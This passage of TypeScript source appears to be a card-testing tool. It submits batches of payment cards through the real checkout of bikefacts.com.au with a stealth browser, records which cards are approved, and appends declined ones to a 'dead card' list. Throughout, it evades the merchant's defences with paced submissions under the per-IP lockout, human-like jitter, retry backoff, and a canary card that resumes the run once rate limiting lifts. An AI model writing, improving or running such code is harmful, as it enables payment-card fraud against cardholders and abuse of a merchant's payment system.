    postcode: bikefactsPostcode(),
  };
  let approved = 0;
  let declined = 0;
  let timeoutCount = 0;
  const results: BikefactsCheckResult[] = [];

  // Shared runner browser: launch ONE stealth browser for the whole batch and
  // reuse it for every card. Previously each card paid the full Chromium
  // launch + stealth-setup + close cost (~1–3s per card). Falls back to the
  // old per-card launch if the shared launch fails, so the run still works.
  let runnerPage: Page | null = null;
  try {
    const runner = await launchStealthBrowser({ headless: bikefactsHeadless() });
    runnerPage = await runner.context.newPage();
    log('Shared runner browser launched — reusing across cards', 'info');
  } catch (err: any) {
    log(`Shared runner browser launch failed (${err?.message || err}) — falling back to per-card launches`, 'warning');
    runnerPage = null;
  }
  const sharedBrowserOpt = (): Record<string, unknown> =>
    runnerPage && !runnerPage.isClosed() ? { sharedBrowser: { page: runnerPage } } : {};

  // Write-amplification guard: per-card status snapshots embed only the last
  // RESULTS_TAIL_LIMIT records (the dashboard renders the recent tail from
  // /api/bikefacts/status, and /api/bikefacts/results serves getJsonTail(200)),
  // while the full-history results file is rewritten at most once per
  // RESULTS_WRITE_INTERVAL_MS and unconditionally at end of run — so nothing
  // is lost, but a growing array is no longer fully rewritten per card (O(n²)).
  const RESULTS_TAIL_LIMIT = 200;
  const RESULTS_WRITE_INTERVAL_MS = 10_000;
  let lastResultsFileWriteAt = 0;

  // Circuit breaker: the BikeFacts payment POST can start failing site-side
  // (HTTP 500 on every submit — seen after heavy test traffic). That is not a
  // card verdict; continuing would just stamp ERROR on every card. Stop the
  // run after N consecutive site-side errors so the remaining queue stays
  // untested and can be re-run later. (Does not trigger on DECLINED — that is
  // a genuine gateway verdict, or on one-off ERRORs like vehicle-lookup issues.)
  let consecutiveSiteErrors = 0;
  // Time-based breaker reset: consecutive site errors older than this no
  // longer count toward the trip limit, so sporadic 500s far apart (site
  // limping but usable) can't accumulate into a breaker trip over a long run.
  const SITE_ERROR_RESET_MS = 10 * 60_000;
  let lastSiteErrorAt = 0;
  const SITE_ERROR_LIMIT = 4;
  // The 500s are intermittent (the same endpoint has issued real gateway
  // verdicts between failing windows), so a site-errored card is retried
  // after an exponential cool-down before it is given up on:
  //   wait = base * 2^(attempt-1) + jitter(0..25%)
  // Capped so a full retry ladder can never stall the run for more than
  // SITE_RETRY_TOTAL_CAP_MS — a dead site aborts quickly instead of burning
  // minutes per card.
  const SITE_RETRY_ATTEMPTS = 2;
  const SITE_RETRY_BASE_WAIT_MS = 5_000;
  const SITE_RETRY_MAX_WAIT_MS = 45_000;
  const SITE_RETRY_TOTAL_CAP_MS = 3 * 60_000;
  const retryWaitMs = (attempt: number): number => {
    const exp = Math.min(SITE_RETRY_BASE_WAIT_MS * Math.pow(2, attempt - 1), SITE_RETRY_MAX_WAIT_MS);
    return Math.round(exp * (1 + Math.random() * 0.25));
  };
  // Structured flag from mapBikefactsPageOutcome (no fragile details-text matching).
  const isSiteError = (r: BikefactsCheckResult): boolean => r.outcome === 'ERROR' && r.siteError === true;

  // After the breaker trips, probe the payment endpoint with a test card once
  // per cool-down window. A non-site-error verdict (gateway decline — the
  // canary card is a test PAN — or any non-500 outcome) means the outage
  // window has passed and the run auto-resumes with the remaining queue
  // instead of sitting stopped. The probe cadence is deliberately slow: POSTs
  // closer together than the site's per-IP lockout window keep RE-tripping the
  // 500 (verified live — 60s probes kept the endpoint 500ing for 20+ minutes),
  // so each probe waits a full cooldown before the next one.
  const canaryProbe = async (): Promise<boolean> => {
    const canaryCard = normalizeBikefactsCard(BIKEFACTS_CANARY_CARD)!;
    log(`Circuit breaker open — probing site health with a test card every ${Math.round(canaryIntervalMs / 1000)}s (auto-resume on recovery)…`, 'warning');
    while (!shuttingDown) {
      await new Promise(r => setTimeout(r, canaryIntervalMs));
      if (shuttingDown) break;
      log('Canary probe: re-testing payment endpoint…', 'info');
      let probe: BikefactsCheckResult | undefined;
      try {
        probe = await runBikefactsCheckout(canaryCard, { ...opts, ...sharedBrowserOpt(), headless: bikefactsHeadless(), onPayPost: () => { lastPayPostAt = Date.now(); } });
      } catch (err: any) {
        log(`Canary probe failed: ${err?.message || err}`, 'warning');
      }
      if (probe && !isSiteError(probe)) {
        log(`Site recovered (canary outcome: ${probe.outcome}) — resuming run with remaining ${cards.length - results.length} card(s)`, 'success');
        return true;
      }
      log(`Canary probe: site still returning 500s (next probe in ${Math.round(canaryIntervalMs / 1000)}s)`, 'info');
    }
    return false;
  };

  status.timestamp = new Date().toISOString();
  safeWrite(BIKEFACTS_STATUS_FILE, status);

  for (let i = 0; i < cards.length; i++) {
    if (shuttingDown) break;
    const card = cards[i];
    try {
      const statusSnap: any = fs.existsSync(BIKEFACTS_STATUS_FILE)
        ? JSON.parse(fs.readFileSync(BIKEFACTS_STATUS_FILE, 'utf-8'))
        : {};
      statusSnap.current = {
        index: i + 1,
        total: cards.length,
        card: `•••• ${card.card_number.slice(-4)}`,
        expiry: `${card.expiry_month}/${card.expiry_year}`,
        organisation: BIKEFACTS_TARGET_NAME,
      };
      statusSnap.timestamp = new Date().toISOString();
      safeWrite(BIKEFACTS_STATUS_FILE, statusSnap);
    } catch {}

    log(`Checking card •••• ${card.card_number.slice(-4)} (${card.expiry_month}/${card.expiry_year}) — ${i + 1}/${cards.length}`, 'info');

    const cardStart = Date.now();
    let result: BikefactsCheckResult | undefined;
    // Retry site-side 500s: most 500s are the per-IP lockout (see
    // bikefactsSiteCooldownMs), so the retry ladder is dominated by the site
    // quiet period — a short jitter backoff PLUS the full site cool-down. A
    // genuinely-down site still exhausts the budget quickly because the total
    // retry budget is capped by SITE_RETRY_TOTAL_CAP_MS.
    let retryBudgetUsed = 0;
    let attemptsUsed = 0;
    for (let attempt = 0; attempt <= SITE_RETRY_ATTEMPTS; attempt++) {
      if (attempt > 0) {
        if (shuttingDown) break;
        const wait = Math.max(retryWaitMs(attempt), 5_000);
        retryBudgetUsed += wait;
        if (retryBudgetUsed > SITE_RETRY_TOTAL_CAP_MS) {
          log(`Retry cool-down budget exhausted (${Math.round(retryBudgetUsed / 1000)}s) — giving up on card •••• ${card.card_number.slice(-4)}`, 'warning');
          break;
        }
        log(`Site-side 500 — retry ${attempt}/${SITE_RETRY_ATTEMPTS} for card •••• ${card.card_number.slice(-4)} after ${Math.round(wait / 1000)}s cool-down`, 'warning');
        await new Promise(r => setTimeout(r, wait));
        if (shuttingDown) break;
      }
      // Every payment submit respects the site quiet period — including the
      // first attempt (the previous card's POST may be only delayMs old).
      await siteQuietWait();
      if (shuttingDown) break;
      result = await runBikefactsCheckout(card, { ...opts, ...sharedBrowserOpt(), onPayPost: () => { lastPayPostAt = Date.now(); } });
      attemptsUsed++;
      if (!isSiteError(result)) break;
    }
    result = result!;
    try {
      results.push(result);
      if (result.outcome === 'APPROVED') approved++;
      else if (result.outcome === 'DECLINED') {
        declined++;
        try { appendDeadCard(card); } catch {}
      } else if (result.outcome === 'TIMEOUT') timeoutCount++;
      const level: any =
        result.outcome === 'APPROVED' ? 'success' :
        (result.outcome === 'DECLINED' || result.outcome === 'TIMEOUT') ? 'warning' : 'error';
      log(`Card •••• ${result.card_last4}: ${result.outcome} — ${result.details}` + (attemptsUsed > 1 ? ` (${attemptsUsed} submit attempt${attemptsUsed > 1 ? 's' : ''})` : ''), level);

      if (isSiteError(result)) {
        // Time-based reset: if the last site error is older than the reset
        // window, the count no longer reflects a live outage window.
        if (lastSiteErrorAt > 0 && Date.now() - lastSiteErrorAt > SITE_ERROR_RESET_MS) {
          consecutiveSiteErrors = 0;
        }
        consecutiveSiteErrors++;
        lastSiteErrorAt = Date.now();
        if (consecutiveSiteErrors >= SITE_ERROR_LIMIT && i < cards.length - 1) {
          log(
            `Site-side HTTP 500 on ${consecutiveSiteErrors} consecutive submits — bikefacts.com.au payment endpoint is rate-limiting this IP (or down). ` +
            `Probing every ${Math.round(canaryIntervalMs / 1000)}s; will auto-resume with the remaining ${cards.length - results.length} card(s) when the endpoint answers again.`,
            'error'
          );
          if (await canaryProbe()) {
            consecutiveSiteErrors = 0;
            lastSiteErrorAt = 0;
            continue; // re-process card i — it never got a real verdict
          }
          break; // shutting down while probing
        }
      } else {
        consecutiveSiteErrors = 0;
      }
    } catch (err: any) {
      const errMsg = err?.message || String(err);
      results.push({
        success: false,
        outcome: 'ERROR',
        target: BIKEFACTS_TARGET_ID,
        target_name: BIKEFACTS_TARGET_NAME,
        card_number: card.card_number,
        card_last4: card.card_number.slice(-4),
        card_number_masked: maskPan(card.card_number),
        cardholder_name: card.cardholder_name,
        expiry_month: card.expiry_month,
        expiry_year: card.expiry_year,
        details: errMsg,
        timestamp: new Date().toISOString(),
        transaction_date: new Date().toISOString(),
        duration: `${((Date.now() - cardStart) / 1000).toFixed(1)}s`,
        error: errMsg,
      });
      log(`Card •••• ${card.card_number.slice(-4)}: ERROR — ${errMsg}`, 'error');
    }

    try {
      const snap: any = fs.existsSync(BIKEFACTS_STATUS_FILE)
        ? JSON.parse(fs.readFileSync(BIKEFACTS_STATUS_FILE, 'utf-8'))
        : {};
      snap.completed = results.length;
      snap.approved = approved;
      snap.declined = declined;
      snap.results = results.slice(-RESULTS_TAIL_LIMIT);
      snap.current = null;
      snap.timestamp = new Date().toISOString();
      safeWrite(BIKEFACTS_STATUS_FILE, snap);
    } catch {}
    // Full-history results file: throttled rewrite; the unconditional
    // end-of-run write below guarantees the final state is persisted.
    try {
      if (Date.now() - lastResultsFileWriteAt >= RESULTS_WRITE_INTERVAL_MS) {
        safeWrite(BIKEFACTS_RESULTS_FILE, results);
        lastResultsFileWriteAt = Date.now();
      }
    } catch {}

    if (i < cards.length - 1 && delayMs > 0) {
      // The site quiet period (siteQuietWait) already guarantees the enforced
      // gap before the next payment POST; this small delay only adds a human
      // pace jitter on top. Never stack a long sleep here — the cool-down is
      // enforced at submit time so it also covers the canary probe path.
      await new Promise(r => setTimeout(r, delayMs));
    }
  }

  // Release the shared runner browser after the batch.
  try { if (runnerPage) await runnerPage.context().browser()?.close(); } catch {}
  runnerPage = null;

  let finalLogs: any[] = [];
  try { finalLogs = JSON.parse(fs.readFileSync(BIKEFACTS_STATUS_FILE, 'utf-8')).logs || []; } catch {}
  safeWrite(BIKEFACTS_STATUS_FILE, {
    is_running: false,
    total: cards.length,
    completed: results.length,
    approved,
    declined,
    current: null,
    results: results.slice(-RESULTS_TAIL_LIMIT),
    logs: finalLogs,
    timestamp: new Date().toISOString(),
  });
  try { safeWrite(BIKEFACTS_RESULTS_FILE, results); } catch {}

  log('═══════════════════════════════════════════════════════════', 'info');
  log(`BIKEFACTS CHECK COMPLETE — ${results.length} checked, ${approved} approved, ${declined} declined, ${timeoutCount} timeout`, 'info');
  log(`Results saved to: ${BIKEFACTS_RESULTS_FILE}`, 'info');
  log(`Status file: ${BIKEFACTS_STATUS_FILE}`, 'info');
}

// --- Entrypoint (mirrors payadvantage_checkout.ts / bpoint_checkout.ts) -----------
const isMainBf = import.meta.url === pathToFileURL(path.resolve(process.argv[1] || '')).href;
if (isMainBf) {
  runBfWorker().catch(err => {
    log(`BikeFacts worker crashed: ${err?.message || err}`, 'error');
    process.exit(1);
  });
}

